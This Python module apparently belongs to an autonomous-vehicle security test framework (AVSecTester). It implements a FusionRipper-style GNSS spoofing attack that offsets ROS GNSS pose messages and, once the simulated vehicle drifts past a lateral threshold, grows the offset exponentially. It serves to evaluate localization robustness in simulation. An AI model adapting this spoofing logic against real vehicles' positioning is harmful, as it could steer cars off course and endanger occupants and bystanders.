"""ROS GNSS FusionRipper profile through public AVSecTester attack interfaces.

Feedback is completed physical box-center distance to the fixed route, with a
declared straight evaluation window. The GNSS offset stays active over the whole
run. Exponential progression uses fresh GNSS source slots, never wall time or
forwarded spoofed position feedback. No direct simulator access.
"""

__all__ = ['FusionRipperAttack', 'FusionRipperRuntime']
from copy import deepcopy
import json
import math
from pathlib import Path
import numpy as np
from avsectester.attack import AVStackAttackAction
from avsectester.data_types import RosMessage
from .attacks import ConstantGnssOffsetAttack, ConstantGnssOffsetRuntime, TOPIC, ROS_TYPE


class FusionRipperAttack(ConstantGnssOffsetAttack):
    def __init__(self, reference_route_path, amplitude_m=1., onset_s=0., duration_s=240.,
                 direction=1, attacker_horizontal_rms_m=.054, attacker_noise_seed=819,
                 feedback_threshold_m=.295, growth_factor=1.05, input_period_s=.05,
                 max_offset_m=2., feedback_window_start_m=10., feedback_window_end_m=160.,
                 activation_station_m=None):
        super().__init__(reference_route_path, amplitude_m, onset_s, duration_s, direction,
                         attacker_horizontal_rms_m, attacker_noise_seed)
        if amplitude_m <= 0:
            raise ValueError('Positive profiling offset required')
        for k,v in [('feedback_threshold_m',feedback_threshold_m),('input_period_s',input_period_s),('growth_factor',growth_factor)]:
            if not math.isfinite(v) or v <= 0:raise ValueError(k)
            setattr(self,k,float(v))
        if max_offset_m is not None and (not math.isfinite(max_offset_m) or max_offset_m < amplitude_m):
            raise ValueError('Invalid cap; use None for unbounded growth')
        self.max_offset_m=None if max_offset_m is None else float(max_offset_m)
        if growth_factor <= 1:raise ValueError('Invalid growth')
        if not all(math.isfinite(x) for x in [feedback_window_start_m,feedback_window_end_m]) or feedback_window_start_m >= feedback_window_end_m:raise ValueError('Invalid feedback window')
        self.feedback_window_start_m=float(feedback_window_start_m);self.feedback_window_end_m=float(feedback_window_end_m)
        reference=json.loads(Path(self.reference_route_path).read_text());self.straight_entry_s=self.route.project(reference['straight_entry_xy'])[0]
        self.attacker_horizontal_rms_m=attacker_horizontal_rms_m
        if activation_station_m is not None and not math.isfinite(activation_station_m):raise ValueError("Invalid activation station")
        self.activation_station_m=activation_station_m

    def create_runtime(self,segment,artifacts):
        self.validate_segment(segment)
        return FusionRipperRuntime(self.route,self.amplitude_m,self.onset_s,self.duration_s,self.direction,
            self.attacker_axis_stddev_m,self.attacker_noise_seed,self.feedback_threshold_m,self.growth_factor,
            self.input_period_s,self.max_offset_m,self.straight_entry_s,self.feedback_window_start_m,self.feedback_window_end_m,self.activation_station_m)


class FusionRipperRuntime(ConstantGnssOffsetRuntime):
    def __init__(self,route,amplitude,onset,duration,direction,attacker_axis_stddev_m=0.,attacker_noise_seed=0,
                 feedback_threshold_m=.295,growth_factor=1.05,input_period_s=.05,max_offset_m=2.,
                 straight_entry_s=0.,feedback_window_start_m=10.,feedback_window_end_m=160.,activation_station_m=None):
        super().__init__(route,amplitude,onset,duration,direction,attacker_axis_stddev_m,attacker_noise_seed)
        self.threshold=feedback_threshold_m;self.factor=growth_factor;self.period_ns=round(input_period_s*1e9)
        self.cap=max_offset_m;self.entry=straight_entry_s;self.window=(feedback_window_start_m,feedback_window_end_m)
        self.phase='profiling';self.index=0;self.trigger=None;self.last_slot=None;self.last_stamp=None;self.applied={}
        self.noise=np.zeros(2);self.normal=None;self.station=None
        self.activation_station_m=activation_station_m;self.activated=activation_station_m is None;self.activation_time=None

    def step(self,context):
        state=context.physical_state
        if state is None or state.ego is None:raise ValueError('Declared physical-state feedback required')
        pose=np.asarray(state.ego.pose);center=(pose@np.r_[np.asarray(state.ego.box_center),1.])[:2]
        station,self.lateral,tangent=self.route.project(center);self.station=station-self.entry
        self.normal=np.array([-tangent[1],tangent[0],0.])*self.direction
        self.noise=self.attacker_rng.normal(0.,self.attacker_axis_stddev_m,size=2) if self.attacker_axis_stddev_m else np.zeros(2)
        if self.attacker_axis_stddev_m:context.record_output('attacker_localization.xy_error_m',self.noise.copy())
        self.feedback_time=float(state.t)
        return (AVStackAttackAction(TOPIC,self.transform),)

    def transform(self,message,context):
        stamp=message.fields['header']['stamp'];ns=int(stamp['sec'])*10**9+int(stamp['nanosec']);elapsed=ns-self.origin_ns
        if not self.onset_ns<=elapsed<self.onset_ns+self.duration_ns:return message
        if message.type!=ROS_TYPE or message.fields['header']['frame_id']!='map':raise ValueError('Expected map GNSS pose')
        if not self.activated:
            if self.station < self.activation_station_m:return message
            self.activated=True;self.activation_time=elapsed*1e-9
        duplicate=ns in self.applied
        if duplicate:
            evidence=deepcopy(self.applied[ns])
        else:
            if self.last_stamp is not None and ns < self.last_stamp:raise ValueError('Out-of-order fresh GNSS sample')
            slot=(elapsed-self.onset_ns)//self.period_ns;progression=slot!=self.last_slot
            in_window=self.window[0]<=self.station<=self.window[1]
            if progression and self.phase=='profiling' and in_window and abs(self.lateral)>=self.threshold:
                self.phase='aggressive';self.trigger=elapsed*1e-9
            if progression and self.phase=='aggressive':self.index+=1
            logarithm=math.log(self.amplitude)+self.index*math.log(self.factor)
            if self.cap is None:
                amplitude=math.exp(logarithm);clipped=False
            else:
                amplitude=math.exp(min(logarithm,math.log(self.cap)));clipped=logarithm>math.log(self.cap)
            if not math.isfinite(amplitude):raise ValueError('Non-finite GNSS profile amplitude')
            offset=self.normal*amplitude;offset[:2]+=self.noise
            evidence=dict(mode='fusionripper',phase=self.phase,source_stamp_ns=ns,elapsed_s=elapsed*1e-9,
                amplitude_m=amplitude,aggressive_index=self.index,trigger_time_s=self.trigger,
                input_slot=int(slot),progression_tick=bool(progression),input_period_s=self.period_ns*1e-9,
                physical_feedback_time_s=self.feedback_time,physical_lateral_m=self.lateral,
                feedback_station_from_straight_entry_m=self.station,feedback_window_m=self.window,
                feedback_in_window=bool(in_window),feedback_threshold_m=self.threshold,
                activation_station_m=self.activation_station_m,activation_time_s=self.activation_time,
                route_normal_xyz=self.normal.copy(),attacker_error_xy_m=self.noise.copy(),
                offset_xyz_m=offset.copy(),clipped=clipped,direction=self.direction)
            self.last_slot=slot;self.last_stamp=ns;self.applied[ns]=deepcopy(evidence)
        fields=deepcopy(message.fields);p=fields['pose']['pose']['position'];before=np.array([p[k] for k in 'xyz']);after=before+evidence['offset_xyz_m']
        for k,value in zip('xyz',after):p[k]=float(value)
        evidence.update(before_xyz_m=before,after_xyz_m=after,duplicate=duplicate)
        context.record_output('gnss.adaptive.apply',evidence)
        return RosMessage(message.type,fields)
